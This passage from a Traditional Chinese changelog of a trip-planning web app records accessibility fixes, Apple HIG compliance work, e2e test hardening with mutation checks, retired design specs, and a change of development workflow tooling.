- **其餘文件跟著這條通則對齊（#1156，post-ship 同步）**：`DESIGN.md` 的 canonical 色票表補齊規則指名要用的三顆 token（`-text` / `-text-on-tonal` / `-fill`），並修掉兩個與 `tokens.css` 對不上的色碼（`-subtle` `#FBEEE4`→`#F4EDE3`、`-bg` `#F7DFCB`→`#E9DBC8`）—— 讀者若照舊值算對比會得到錯的數字；同時把 §AI Authorize Card / §AI Consent Sheet 三處「`--color-accent` 實心 + 白字」改回 code 實際用的 `--color-accent-fill`（白字疊 `#A97A4A` 只有 3.77:1，照文件寫就會生出新的違規）。`README.md` 的 accent 色碼從早已退場的 `#D97848` 更正為 `#A97A4A`。`openspec/specs/terracotta-page-layout` 的「Day tab dayColor underline」標記為已被取代 —— 它要求 active day tab 用 `color: var(--color-accent)`，同時撞上本通則與 v2.57.45 的實心膠囊改版。

## [2.57.50] - 2026-07-25

### Fixed
- **master CI 連紅約 30 小時的 a11y 守衛修好了，而且它從頭到尾都沒真的守到手機**：`tests/e2e/a11y-axe.spec.js` 的「帳號 sheet」場景在 `mobile-chrome` 與 `mobile-safari` 兩個 project 都 `locator.click` 逾時 30 秒（`chromium` 綠），從 2026-07-24 09:27 起連續 12 個以上的 master run 都是同樣這兩支。**根因有兩層**：(1) 測試找的 `data-testid="account-circle"` 在 `src/` **根本不存在** —— 手機 header 帳號圓圈的真名是 `titlebar-account`（`AccountCircle.tsx`），`account-circle` 只是它的 CSS class 前綴 `.tp-account-circle`；(2) 於是 `.or()` 每次都只剩桌機側欄的 `sidebar-account-card`，而 `.or()` 是**按 DOM 順序**挑、不是「挑第一個有 match 的 locator」，`.first()` 在手機視窗下就挑到那顆被 `@media (max-width: 1023px)` 反向藏起來的桌機 chip，`click` 永遠等不到 `visible`。改為用正確 testid ＋ `.filter({ visible: true })`，三個 project 全綠、每支從 30 秒逾時降到 1.4–1.8 秒。
- **同一支守衛的三個 fail-open 一併關掉**（不然它下次漂走還是靜默）：(1) 原本 `if (await trigger.count())` 在找不到入口時**直接跳過整段互動**、只掃 `/trips` 預設狀態就綠 —— 這正是本次 testid 寫錯卻沒人發現的結構原因（桌機那顆恰好 match 到，count 才沒有歸零）。改為 `toHaveCount(1)` 硬斷言「當前 viewport 恰好一顆可見入口」，0 顆代表 testid 又漂了、2 顆代表 form factor 的 `display` 切換壞了。(2) 原本**全程沒有斷言 sheet 真的開了**：`openSheet` 只設 flag、導航仍是 `<Link to="/account">`，flag 沒生效就退化成 `/account` 全頁 fallback，而 `/account` 本來就在同檔的 `PAGES` 掃描清單裡、已知乾淨 → 掃到全頁照樣綠。改為斷言 sheet overlay 的 `role="dialog"`（`aria-label="帳號"`）可見。(3) `AccountPage` 是 lazy（`main.tsx` 的 `lazyWithRetry`）且 sheet 內包 `<Suspense fallback={null}>`，**overlay 外殼可見時 body 可能還是空的** —— 原本靠 `waitForTimeout(300)` 恰好蓋住這段，改成斷言式等待後必須明寫，否則掃到的是空 sheet。補上「sheet 內的 `account-page` 可見」第二道斷言。三道各管一種失效模式，是**疊加不是取代** —— 只留一道就會在另外兩種情況下靜默放行。
- **三道新斷言都做過 mutation 實測**（綠燈不算驗過）：testid 改回 `account-circle` → 在 `toHaveCount(1)` 轉紅（`Expected: 1, Received: 0`，6.1 秒，不是原本那種 30 秒的謎樣逾時）；拿掉 `AccountCircle` 的 `onClick={() => openSheet(location)}` 讓它退化成全頁導航 → 在 `role="dialog"` 斷言轉紅；把內容斷言的 testid 改成不存在的名字 → 在該斷言轉紅。第一次做 mutation 時正則縮排數錯導致改壞沒生效、測試假綠，靠比對「改壞後 `openSheet` 出現次數應為 0」才抓到 —— **mutation 本身也要驗它有沒有真的改到**。第 (3) 個 fail-open 是自審時發現「我把 `waitForTimeout(300)` 拿掉換成斷言」這個動作自己開的洞，補回去才完整。
- 純測試變更，`src/` 零改動（產品行為本來就是對的，桌機那支綠也是真的綠）。

## [2.57.49] - 2026-07-25

### Fixed
- **純鍵盤使用者看得到焦點停在哪了（#1158）**：`css/tokens.css` 有兩處全域 `:focus-visible { outline: none }` 把按鈕／連結／`role="button"` 的焦點指示拔掉卻沒補替代，純鍵盤使用者按 Tab 完全不知道自己在哪。改為 `outline: none; box-shadow: var(--shadow-ring)`，對齊檔案裡 `.tp-btn`／titlebar 按鈕等元件本來就在用的寫法。**同一次補上守護測試**（掃描所有 `:focus-visible` 規則，凡是 reset 了 outline 又沒提供可見指示就 fail）—— 它第一次靜默漂走就是因為沒有守護，修復與守護必須同時落地。既有輸入元件的邊框變色替代方案不在此限。真瀏覽器 Tab 過確認焦點框出現。
- **地圖頁（root tab）補安全區收邊（#1163）**：`GlobalMapPage` 的浮動 header 與底部景點卡改吃 `env(safe-area-inset-*)` 與 `--nav-overlay-h`，對齊行程地圖頁既有作法。⚠️ **實際影響面比 #1117 盤點時所述小得多**：`/map` 對「有任何行程」的帳號一律 redirect 到 `/trip/:id/map`（那頁的安全區早已存在且有測試鎖住），只有一條行程都沒有的帳號才會落到這個畫面。缺口為真但屬罕見路徑。

### Changed
- **對比守衛改成真的解析 `tokens.css`，砍掉說謊的那支測試（#1153）**：既有的 tokens 單元測試（本來就在 `readFileSync` 解析 `css/tokens.css`）擴充為動態抽出 light／dark 兩份色票 hex、實作 WCAG 相對亮度與對比計算，斷言目前柔褐色盤裡「淺底上文字／UI」用途的 pair 達標（文字 ≥4.5:1、非文字 UI ≥3:1），accent 系列依用途分工套不同門檻。同一次刪除獨立的對比測試檔 —— 它兩端寫死同一份**已退役兩年的 Ocean 藍色盤**，結構上不可能失敗。開發過程中第一次跑就真紅（`body.dark` 在檔內出現兩次，抓錯 block），另做過 mutation 驗證（故意改壞色票會 fail）。

### Added
- **證實既有 e2e axe 掃描為何漏抓行程一覽頁的已知違規（#1154）**：根因不是頁面沒排進掃描清單（`/trips` 本來就在），而是守衛只驗 `goto` 後的**預設頁面狀態** —— 兩個違規節點分別要靠 `:hover` 偽類（新增行程卡）與條件渲染（已封存篩選結果為零時的重設按鈕）才摸得到。新增兩支場景用真滑鼠 hover 與真篩選觸發，實測 axe 確實抓得到（contrast 3.24 與 3.65，門檻 4.5），先以預期失敗標記追蹤。**下游把對比修好後，這個標記會因「預期失敗卻通過」而報錯，不會有人忘記收尾。** 這是 #1150「先查明再擴大掃描」順序的落地。

## [2.57.48] - 2026-07-25

### Docs
- **文件 token / 架構漂移修正（零 code 變更）**：`css/tokens.css` 是 single-theme（只有 `body.dark` + `body.theme-print`），但多份文件仍宣稱「6 套主題」，且 19 個檔案引用早已不存在的 `css/shared.css`。逐項對照 `tokens.css`（142 個 token）驗證後修正 —— `docs/adr/0003` Status 標註原始 Context 前提已失效並改寫（決策本身仍有效，只是「多主題」不再是採用 `@theme` 的理由）、`ARCHITECTURE.md` 與 `README.md` 改為 single-theme + dark mode、`tp-ux-verify/references/tokens.md` 整份重寫（改為只列 token 名與用途、**不再複製會漂的色值** —— 上一版複製了 6 主題全表，主題退場後整份腐爛沒人發現）。
- **`tp-ux-verify/references/page-structure.md` 全檔重寫**：原內容教的是多頁靜態 HTML 架構（`edit.html`／`setting.html` + `js/shared.js` + `.page-layout`／`.container`／`.sticky-nav`），它引用的 9 個檔案裡 5 個已刪除，`index.html` 雖仍在但已是 Vite SPA entry、不再是舊文描述的多頁骨架。改為指向現行 React SPA 結構（`index.html` → `src/entries/main.tsx`、`src/components/shell/` 各元件角色、三種版面形態），且刻意寫成「指路」而非複製結構細節。

### Removed
- **7 份 openspec spec 退役／改寫**：逐條對照 `tokens.css` 驗證後，`design-tokens`（28 個 token 中 20 個不存在）、`warm-neutral-palette`（29 中 26）、`light-mode-colors`（11 中 11）、`font-size-scale`（15 中 15）、`semantic-colors`（7 中 5）、`hover-system`（2 中 2）、`tailwind-v4-theme`（70 中 47）全部停在 Tailwind v4 遷移之前 —— 它們的首行是 `## ADDED/MODIFIED Requirements`，本身就是 change delta 被放進 `specs/` 當成持續有效的規格。改寫為 tombstone，各附退役原因與逐條 Requirement 去向表，並在 `tailwind-v4-theme` 留下完整的舊名→新名對照（`--fs-*`→`--font-size-*`、`--ease-apple`→`--transition-timing-function-apple`、`--tap-min`→`--spacing-tap-min` 等）供讀到舊文件的人查。`custom-scrollbar` 是唯一保留為 active 的一份：原斷言的四個硬編碼色碼（`#C4C0BB` 等中性灰）已隨色盤換代失效，改為引用 `--scrollbar-thumb` token；結構斷言（6px／圓角／軌道透明）仍正確。**「元件層不得自行宣告捲軸」那條改寫成記錄現況而非 `SHALL 不存在`** —— 實測 `src/` 有 6 處元件層宣告（4 處刻意隱藏的滑動列合規，2 處窄捲軸用 `--color-border`／`--color-line-strong` 而非捲軸 token），寫成 SHALL 會是一條落地當下就紅的規則。兩處窄捲軸標為已記錄偏離，要收斂需先加窄捲軸專用 token。
- **skill reference 與 memory-sync 的 pre-SPA 化石段落刪除**：`coding-standards.md` 的檢查範圍列了 `js/`／5 個 `css/*.css`／多頁 `html/`／`server/`（全不存在）、`rules-architecture.md` 的 CSS/JS 拆分表與舊三欄斷點、`rules-testing.md` 的觸發規則（`data/trips-md/`、`js/app.js`、`edit.html`… 從來不會被觸發）、`css-hig-rules.md` 的「陷阱 1」捲動中和解法。一律刪除而非改檔名 —— 只改檔名會讓化石看起來新鮮。`.codex/` 鏡像同步。

### Fixed
- **兩條規則在退役過程中被標為孤兒，而非假裝有歸屬**：`font-size-scale` 的「不得硬編碼 font-size」與 `hover-system` 的「不硬編碼 hover 色」原本要寫成「SoT 為 `DESIGN.md`」，實際 grep 後發現 `DESIGN.md` 只有字級表與 hover token 定義、**沒有那兩條禁令**，守護測試也隨 `shared.css` 消失。改標 🔶 孤兒並寫明要它生效需補什麼（見 #1150），避免製造正是本次在清理的那種無主規則。同理，`css-hig-rules.md` 陷阱 1 原本要指向 `CONTEXT.md`／`DESIGN.md`，查證後兩處都沒有捲動內容，改為明講「這塊目前沒有文件擁有」並指向既有 e2e。

## [2.57.47] - 2026-07-25

### Changed
- **Matt Pocock 工作流改為專案預設，gstack 降為補位（owner 2026-07-25）**：原本 Matt 工作流只是 Apple HIG effort 的例外，現在是全專案預設。`CLAUDE.md` 的 Pipeline 改寫為 matt 主線 —— `grill-with-docs → [to-spec → to-tickets →] implement → /ship → land → canary`，`/implement` 內部驅動 `/tdd`、收尾跑 `/code-review`；加上 context 衛生（`to-tickets` 前不要 compact，接近 smart zone 就 `/handoff`）與三條 on-ramp（`/triage` 只給外部湧入的 issue、`/diagnosing-bugs` 先建會變紅的指令、`/wayfinder` 產決策不產交付物且要交棒到 `/to-spec`）。三個替換：`/office-hours`→`/grill-with-docs`、`/review`→`/code-review`、`/investigate`→`/diagnosing-bugs`。
- **保留 13 個 gstack skill**（盤點確認 matt 無對應）：發版鏈 `/ship`→`/land-and-deploy`→`/canary`、瀏覽器行為 QA `/qa`、視覺保真 `/design-review`（與 `/qa` 不可互相取代）、`/browse`、`/cso`、`/retro`、`/document-release`、`/plan-eng-review`、`/simplify`、專案自訂 `/tp-code-verify`。
- **`/tp-team` 不再是 code change 的強制第一步** —— 它與 `/implement` 是同一位置的兩套 orchestration，matt 優先即讓位；需要其 orchestration 時仍可用。行程資料仍走 `tp-*` data skills 直接打 API。

### Docs
- **新增「Matt skill 的呼叫限制」一節**：13 個 matt skill 有 `disable-model-invocation: true`，agent 不能自主呼叫、只能 owner 打 `/name`，而主線骨幹（`grill-with-docs` / `to-spec` / `to-tickets` / `implement` / `triage` / `wayfinder` / `handoff`）全在其中 —— **agent 無法自己起頭一條主線**。且 session 的 available-skills 清單只列得出可自主呼叫的 9 個，**不能拿它判斷有沒有安裝**（2026-07-25 實測誤判過，要確認就直接看 plugin cache 目錄）。
- **消除 `CLAUDE.md` 內部矛盾**：mockup-first hard gate 標記為已退役（2026-07-23 Apple HIG 成上位 SoT）。此前 Hard Rules 仍把它列為現行規則，但同文件的 Design SoT 段與 memory 都記載已退役。`/tp-claude-design` 仍可用於探索視覺方案，但不是 gate。
- 註記 `openspec/specs/` 底下多數檔案首行是 `## ADDED/MODIFIED Requirements`（change delta 被當成規格放進 specs/），讀之前先確認它是規格還是某次變更的差異檔。

## [2.57.46] - 2026-07-24

### Docs
- **DESIGN.md 同步本批 UI/UX 改動（`/document-release`）**：補上三處 SoT 準確度缺口 —— (1) 手機全域字級放大（`@media ≤760px` root `font-size:106.25%` → Compact 欄 rem 字級等比 +6.25%、spacing/radius px 不變，v2.57.42）；(2) root tab「常駐不隱藏」新增唯一例外「手機軟鍵盤彈出時收起」（`data-kb-open` 機制 + composer/POI 卡以 `--nav-overlay-h`=80px 讓位、間距 8px，v2.57.41）；(3) Compact header trailing 順序＝主要動作·⋯·帳號圓圈（v2.57.42）。Day tab 統一色系 / 比照 root tab 已於 v2.57.45 / v2.57.40 同步。其餘 README/ARCHITECTURE/CLAUDE 無需更新（本批全為 UI 打磨、無 API/架構/CLI 變更）。

## [2.57.45] - 2026-07-24

### Fixed
- **手機帳號頁沒有關閉按鈕、回不了主畫面（owner 2026-07-24 grill；僅手機、桌機不改）**：手機是全螢幕 AccountSheet，內部 AccountPage 的 sticky TitleBar（z-index `--z-sticky-nav`=200）在空間上蓋住 sheet 右上的 ✕（原 z-index:1）→ `elementFromPoint` 命中 titlebar、✕ 點不到（這也是為何「有 ✕ 卻關不掉」）。`@media (max-width:1023px)` 下把 ✕ 提到 titlebar 之上（用 `.account-sheet-panel .account-sheet-close` 加 specificity 蓋過 base 的 z-index:1）。桌機 sheet 是較窄右側面板、✕ 本就可點，不動。真瀏覽器（mobile 390px）驗證：✕ z-index 210、`elementFromPoint` 命中 ✕、可點。

### Changed
- **地圖模式 Day tab 移除「依日期不同顏色」→ 統一色系（owner 2026-07-24 grill）**：`MapDayTab`（地圖與行程明細共用）的 idle eyebrow 先前在地圖模式依 `dayColor(dayNum)` 上色（DAY 1 藍、DAY 2 綠…對應 polyline）。移除 → **idle muted、active 實心 accent-fill**，地圖與行程明細完全一致、都不套 per-day 色。per-day 顏色只留地圖 **polyline** 與 **entry card**（不動，grill 確認）。同步更新 DESIGN.md「Day palette exception / 地圖 chrome 子例外 / Tab 規格 / Day color 規範」四處。

## [2.57.44] - 2026-07-24

### Fixed
- **桌機行程頁 Google POI 卡未置中在地圖（接續 v2.57.43，prod QA 抓到）**：POI 卡浮出時跑到 viewport 中央（跨在時間軸/地圖交界），而非右欄地圖底部中央。root cause：`TripSheet` 為修 sheet 內 sticky 失效，把 `.trip-sheet-body .trip-map-rail` 覆蓋成 `position: static`，導致 POI 卡（absolute）找不到定位包含塊、逃逸到 viewport。改成 `position: relative`（in-flow layout 與 static 等同、無位移，但建立定位包含塊）→ POI 卡依 rail 精確置中。prod 真瀏覽器驗證：卡片中心與地圖欄中心對齊（offset 0）、完全落在地圖欄內、距底 16px。

## [2.57.43] - 2026-07-24

### Fixed
- **桌機行程頁：收合 stop 不再移動地圖（owner 2026-07-24 grill）**：先前收合 stop 造成時間軸版面位移，觸發 `TripMapRail` scroll-spy 的 `IntersectionObserver` 誤 pan 到別天中心（「移來移去」）。收合後短暫（600ms）抑制 scroll-spy → **地圖原地不動**；展開仍飛到該 stop（zoom 16）不變。

### Added
- **桌機行程頁地圖可點 Google 原生 POI（owner 2026-07-24 grill）**：`TripMapRail` 的 `<TpMap>` 補 `onPoiClick`/`onMapClick`（開 `clickableIcons`），行為同地圖頁 —— 點 Google POI → 浮出 `GooglePoiCard`（店名 + X + 「在 Google 地圖開啟」開新分頁），浮在右欄地圖底部中央；與行程 stop focus 互斥（選 POI 清 stop focus、展開 stop 清 POI 卡）。桌機限定（TripMapRail 本就 `!isDesktop return null`）。

## [2.57.42] - 2026-07-24

### Changed
- **手機行程明細 header 常駐帳號圓圈（#1140 item 1）**：行程 tab 檢視某行程時的 header（TripTitleSwitcher + ＋/⋯）先前缺帳號圓圈，補上 `<AccountCircle/>` —— 與聊天/地圖/行程列表 header 一致（HIG trailing 順序：主要動作 · ⋯ · 帳號，account 排在 actions 之後即最右）。桌機由既有 CSS 隱藏。真瀏覽器（mobile 390px）驗證：帳號圓圈可見、44px 觸控區、最右。
- **手機字體全域調大（#1140 item 6）**：`@media (max-width:760px)` 下把 root `font-size` 從瀏覽器預設 16px 提到 **17px**（`106.25%`，iOS HIG body 標準）。所有 rem-based 字級（body/headline/footnote/caption…）等比放大 6.25%；spacing/radius 是 px 不受影響 → 版面不動、只有字變大。輸入框仍 ≥16px（`max(16px,1em)` 以 1em=17px 計）不觸發 iOS 聚焦縮放。真瀏覽器驗證：root/body 17px、無橫向捲動。

## [2.57.41] - 2026-07-24

### Changed
- **聊天輸入框／地圖 POI 卡與 root tab 間距過高（#1140 item 8/9）**：底部浮動玻璃膠囊實測 top 距螢幕底 72px（bottom 12px + 膠囊高 60px）。`--nav-height-mobile` 88→**80px**（72 footprint + 8px 呼吸間距）；聊天 composer 間距 16→**8px**、地圖 POI 卡另移除多疊的 12px（原本 `12px + overlay` 造成卡片底距 100px、間距 28px）→ 現兩者都距螢幕底 80px、與膠囊間距一致 8px。composer 另補 `env(safe-area-inset-bottom)`，notch 機型間距一致。真瀏覽器（mobile 390px）量測驗證。

### Added
- **手機軟鍵盤彈出時收起 root tab（#1140 item 10，Apple HIG）**：`useKeyboardInset` 偵測到鍵盤（visualViewport inset 超過 120px 門檻，過濾 Safari URL bar 顯隱誤觸）時，在 documentElement 掛 `data-kb-open`，CSS 把底部浮動膠囊往下滑出畫面（打字把螢幕讓給內容＋鍵盤）；鍵盤收起沿既有 transition 滑回。捲動不受影響（root tab 常駐，只有鍵盤才收）。hook 改由 app root（`KeyboardInsetTracker`）**全站掛一次**（原只在聊天頁），故所有頁面都收 tab；聊天 composer 仍讀全站 `--kb-inset` 上移。真瀏覽器驗證：掛 `data-kb-open` → 膠囊 `translateY 84px` 滑出視窗底（navTop 856 > vh 844）。

## [2.57.40] - 2026-07-24

### Changed
- **Day tab（行程明細＋地圖共用）樣式比照 root tab（#1140 item 3）**：`MapDayTab` / `.tp-map-day-tab` 的 active 從「淡 tonal pill（14% day-color tint）」改為**實心 accent-fill 膠囊**，與底部 root tab（`.tp-global-bottom-nav-btn.is-active`）同一 token（`--color-accent-fill` + `--color-accent-foreground`）與形制 —— owner 2026-07-24「Day tab 比照 root tab」，overturns 2026-07-17「淡 tonal」sign-off。per-day polyline 對應改只由 **idle** eyebrow 顏色承載，不再進 active 底色（避免 amber/lime 等淺色天在實心底上白字對比不足；day palette 本就不進 UI chrome）。行程明細與地圖共用同一 `MapDayTab`，一次改兩處。
- **桌機 Day tab 固定寬 + 水平可捲（#1140 item 4）**：桌機（≥1024px）每個 Day tab 固定 88px、置中對齊；容器沿用原生 `overflow-x` 捲動（**不加左右箭頭** —— owner 明示不要）。手機維持內容寬（窄螢幕塞得下更多天 + 觸控捲動順手）。新增 CSS 回歸鎖（active 實心 accent-fill、桌機固定寬）。

## [2.57.39] - 2026-07-24

### Changed
- **聊天／地圖／行程三 tab 共用同一 active trip（#1140 item 7）**：`ActiveTripContext`（persist localStorage `LS_KEY_TRIP_PREF`）是單一真相，聊天與地圖本就讀它，但行程 tab 先前各自 fallback 到清單第一筆／`tripViewState`（上次看的），導致切 tab 會看到不同行程。改為：(1) 行程 tab 無 `?selected` 時優先回到 active trip（桌機 restore 亦然，day-hash 僅在 `tripViewState` 指同一條時沿用）；(2) 反向同步 —— 行程 tab 實際顯示某條明細（`?selected` 有效）時 setActiveTrip，讓 deep-link／重整／桌機還原都跟著同步，不只 card click（embedded TripPage 走 `/trips?selected=` 而非 `/trip/:id`，不會觸發 TripPage 自動 setActive）。新增 item-7 測試（桌機有 active trip → 還原該行程而非第一筆）+ 修測試隔離漏洞（前面 setActiveTrip 洩漏 localStorage 污染後面「無 ?selected」測試）。

## [2.57.38] - 2026-07-24

### Fixed
- **trip switcher 下拉點了打不開（#1140 item 2）**：titlebar 「行程名 ⌄」的 `TripTitleSwitcher` 下拉，被 `.tp-titlebar-title`（h1，`overflow:hidden` 給長標題 ellipsis 用）整個裁掉 → 點標題沒反應、選單看不到（桌機/手機皆中，先前用 offsetHeight/DOM 數會誤判正常，實測 elementFromPoint 才抓到被裁）。改用 **portal 到 body + `position:fixed`**（依 trigger rect 定位，跟 resize/scroll 更新），逃離所有 parent overflow（同時間軸 time-chip popover 作法）；outside-click 同時檢查 portaled dropdown。真瀏覽器驗證：下拉完整顯示 4 條行程 + active checkmark、`elementFromPoint` 命中（真的可見在最上層）。新增回歸測試（portal 到 body、非巢在 wrap、fixed 定位）+ 既有 12 測試全綠。

## [2.57.37] - 2026-07-24

### Docs
- **Apple HIG effort 收官 doc-sync**：`docs/plans/apple-hig-compliance/tickets.md` 加「✅ 交付狀態」表（W0–W15 全 16 票 + W1d 的版本/PR/摘要，含刻意 defer 清單）；`DESIGN.md` + `CLAUDE.md` 的 HIG SoT banner 加「W0–W15 全 2026-07-24 ship 收官」註記指向交付狀態表。純文件、無 code 變更。

## [2.57.36] - 2026-07-24

### Fixed
- **Apple HIG W1d OperationShell depth>1 back footgun（owner 選 A：修 footgun、不做 store 重構）**：owner 2026-07-24 看完三選項修缺點分析後選 A —— 保留 `location.state.depth`（它本就是「隨瀏覽器 history 走的 depth」的正確工具，改 in-memory store 會失去自動 history 追蹤、需 fragile popstate 同步、方向反而差），只修真正的 footgun。原本 `handleBack` 在 depth>1 盲目 `navigate(-1)`，會跳過頁面自帶的未存確認 → 靜默丟資料（latent：目前唯一 depth>1 頁 ChangePoiPage 無 dirty 故未觸發，但為未來陷阱）。新增 `confirmBeforeBack?: (proceed) => void` prop：有未存編輯的頁面被 push 成 depth>1 時提供它，pop 前先過「丟棄變更」確認、確認才 `proceed()` 真 pop；不提供（ChangePoi）維持直接 navigate(-1)、行為不變。depth-gate 的 navigate(-1) 安全機制（v2.33.139，只在確定 in-app push 才 -1、避免冷啟踢出 app）保留。新增 2 個測試（gate 攔截 + 無 hook 行為不變）。

## [2.57.35] - 2026-07-24

### Added
- **Apple HIG W10 地圖 a11y source-lock（marker/route 非純色區分 + /map safe-area）**：owner 2026-07-24 選「現在定義+做」。調查後定義：W10 的 substantive 要求已由既有地圖重設計（v2.56.1）+ marker/route 實作滿足 —— marker 帶站序編號標籤（非純色、色盲可數字辨識）、route 對 approx/偶數日用虛線（color-blind aid）、TitleBar 讓 status bar（`env(safe-area-inset-top)`）、地圖浮卡讓 home indicator（`--nav-overlay-h` + `env(safe-area-inset-bottom)`）。**不做 marker 形狀重設計**（圓形+編號已 color-blind 合規 + HIG-aligned，重設計＝change-for-change's-sake）。新增 4 個 source-lock 測試鎖住這些合規點防 regress。唯一未做：Google zoom 鈕套樣式（需打 Google 內部 class、fragile + CSS injection 風險），刻意 defer。

## [2.57.34] - 2026-07-24

### Added
- **Apple HIG W8 聊天 composer visualViewport（軟鍵盤不擋輸入）**：owner 2026-07-24 選「保留 Enter 送出」（不反轉成 ⌘Enter），W8 只做 visualViewport 首引入。新 `useKeyboardInset` hook：手機軟鍵盤彈出時 layout viewport 不變、`visualViewport` 縮小，`sticky bottom:0` 的 composer 會被鍵盤蓋；hook 用 `visualViewport` 算出被佔高度寫進 `--kb-inset`，composer 依此 `translateY` 上移到鍵盤上方（桌機/收起恆 0、no-op）。新增 7 個測試（inset 計算 / resize 更新 / unmount 清除 / 無 visualViewport no-op / wiring + Enter-送出未改）。手機軟鍵盤實機行為待 owner 真機驗。

## [2.57.33] - 2026-07-24

### Changed
- **Apple HIG W5 玻璃面 a11y（owner 保留玻璃膠囊、只補 a11y）**：owner 2026-07-24 裁定保留浮動玻璃膠囊（iOS 26 Liquid Glass，本身對齊新版 HIG），不動材質，只補兩個無爭議收尾。**G15**：使用者開「降低透明度 / 提高對比」時，**全玻璃面**（不只 tab bar）降級 —— `prefers-reduced-transparency` + `prefers-contrast` 兩個 media 區加 `--blur-glass:0`（關掉 `.tp-bottom-nav`/`.tp-page-bottom-bar` 兩條走 `--blur-glass` 的模糊）+ glass tint 轉不透明 + 兩底部列 color-mix 半透明底顯式蓋全不透明。**G16**：桌機底部列 `left` 從 hardcoded 240px → `var(--sidebar-width-desktop)`（216px，實際 sidebar 寬），原差 24px 露出一條中欄。真瀏覽器確認 sidebar 實寬 216px。新增 4 個守衛測試。

## [2.57.32] - 2026-07-24

### Added
- **Apple HIG W11 完成 — TripTimePicker「12/24 跟系統」（Intl hourCycle）**：時間選擇器改依系統制式顯示/選取（`Intl.DateTimeFormat().resolvedOptions().hour12`；TW 多為 24h、en-US 12h）。**儲存永遠 24h "HH:MM"（I/O 不變、consumer 不動）**；只有 trigger 顯示與 picker 欄依 12/24：12h 模式顯 "1:30 PM"、picker 加 1-12 時欄 + AM/PM 欄（`to12h`/`to24h` 換算，處理 12AM=00 / 12PM=12 邊角）；24h 模式維持 00-23。新增 `hour12?` prop 覆寫（測試/特例用，app 不傳＝跟系統）。共用測試 helper `pickTime` 改 mode-aware。真瀏覽器驗證：時間 chip trigger 在 12h 下顯 "10:45 AM"。新增 29 個測試（15 換算含 12AM/PM 邊角 + 6 12h UI + 8 24h 回歸）。**W11 至此全數完成**（part1 ShareLinkModal + part2 表單 sweep + 本次 12/24）。

## [2.57.31] - 2026-07-24

### Changed
- **Apple HIG W11（part 2）表單/picker/帳號 字級 px→rem**：承 part1（ShareLinkModal），把 W11 最相關的選擇器（`TripSelect` / `TripDatePicker` / `TripTimePicker`）與帳號/AI 面 UI（`AccountCircle` / `AccountSheet` / `AiAuthorizeCard` / `AiConsentSheet`）的 CSS `font-size:NNpx` 全改 rem（÷16，同視覺、獲得瀏覽器字級偏好縮放 / 200% reflow 放大）。7 檔 20 處轉換 + 守衛測試鎖無 px。**刻意排除**：email-templates（email client 不吃 rem）、tripPrintStyles（列印物理單位）、LandingPage SVG `fontSize=`（幾何座標）、tokens.css hero/titlebar display 標題（被 mockup-parity 測試鎖、大文字 rem 價值低）。rem 縮放原理已於 part1 ShareLinkModal 真瀏覽器 live 驗證（相同機制）。

## [2.57.30] - 2026-07-24

### Added
- **Apple HIG W15 Accessibility 守衛 — axe-core 自動掃描**：新 `tests/e2e/a11y-axe.spec.js`，用 axe-core 對 key 頁（行程一覽 / 收藏 / 帳號 + 帳號 sheet）跑無障礙稽核，鎖 serious/critical 違規不得出現（防未來 regress）。地圖/聊天（第三方 canvas / 後端串流）在 e2e 不穩另計。

### Fixed
- **W15 掃出的 2 處色彩對比缺口（W4 收尾）**：(1) 行程一覽 active 篩選 tab —— `.tp-trips-tab.is-active` 原 `--color-accent`（#A97A4A）在 #FFFBF5 上僅 3.65:1（axe serious），改用較深的 `--color-accent-text`（#8A6038 ≈ 5.5:1，仍品牌 terracotta）。(2) 帳號 danger row 說明文字 —— `.tp-account-row.is-danger .tp-account-row-helper` 的 `opacity:0.78` 把 #C13515 混成 #cf6146（3.73:1），移除 opacity → 全 #C13515（≈ 5.3:1）；視覺層級靠字級與 title 粗細維持。light + dark 皆改善。axe 4 測試（3 頁 + sheet）改後全 0 violation。

## [2.57.29] - 2026-07-24

### Fixed
- **Apple HIG W2 桌機/手機跨 1024px 表單流失 — keep-alive（owner 二次確認真修）**：`TripStackLayout` 桌機（3 欄 shell 右欄 sheet）與手機（bare 全頁）原本是兩個結構不同的 tree，跨 1024px（旋轉 / 縮放改 CSS-px）React 會 unmount/remount 操作頁 → 未存表單 state 丟。修法：`<Outlet/>` 只宣告一次、用 `createPortal` 掛在穩定 React tree 位置，DOM 依斷點搬進「桌機 sheet 槽」或「手機全頁 host」（`display:contents` 透明 wrapper）—— React portal children 換 container 只移 DOM、不 remount，故操作頁 instance（含表單 state）跨斷點保留。stable fallback container（detached div）防切換瞬間 slot 尚未 attach 的 null→remount。手機維持 bare 全頁（不加 AppShell chrome）。真瀏覽器實測（/browse 真 viewport resize）：編輯行程頁填未存 marker → 桌機↔手機多次翻轉（700/900/1300/1440px）→ 值全程保留。新增 5 個 wiring source-lock 測試。全套 472 files / 4098 tests 綠。

## [2.57.28] - 2026-07-24

### Changed
- **Apple HIG W11（part 1）ShareLinkModal 字級 px→rem（縮放/字級偏好無障礙）**：owner 2026-07-24 裁定「ShareLinkModal 現在就全頁重寫」。inline `<style>` 的 22 處 `font-size:NNpx` 全改 rem（18→1.125 / 14→0.875 / 13→0.8125 / 12→0.75rem）—— px 不隨使用者瀏覽器字級偏好縮放，rem 才會（WCAG reflow / 放大字級無障礙）。顏色（W4r G9 已 hex→token）與 dark（body.dark token）視為一併吸收完成。新增 zoom 守衛測試（鎖無 px font-size + 無寫死 hex）。真瀏覽器驗證：root font-size 16→20px 時 modal h2 18→22.5px、sub 13→16.25px 等比放大、pills/inputs/按鈕無裁字。W11 其餘（date/time picker 12/24 跟系統、min-height chrome 裁字掃描、app 廣義 px→rem）後續增量。

## [2.57.27] - 2026-07-24

### Changed
- **Apple HIG W3 桌機 TitleBar action 恢復 icon + 可見文字 label（推翻 v2.31.90 icon-only）**：owner 2026-07-24 裁定改回 HIG header 慣例 —— 桌機動作鈕顯示 icon + 文字（可辨識、無障礙），不再 icon-only。`.tp-titlebar-action-label` 從 top-level `display:none` 改為 `display:inline`（桌機顯示），只在 `@media (max-width:760px)` 內隱藏（手機仍 icon-only 圓形）；icon-only 變體（漢堡/kebab/AI 健檢等無文字 trigger）顯式保持不顯 label。title attr tooltip 保留。lock 測試 `v2_31_90-titlebar-action-icon-only` → 改寫為 `w3-titlebar-action-labels`（鎖桌機顯示 + 手機隱藏 + icon-only 例外）。真瀏覽器驗證：桌機收藏頁「探索」action 顯示羅盤 icon + 「探索」文字。

## [2.57.26] - 2026-07-24

### Added
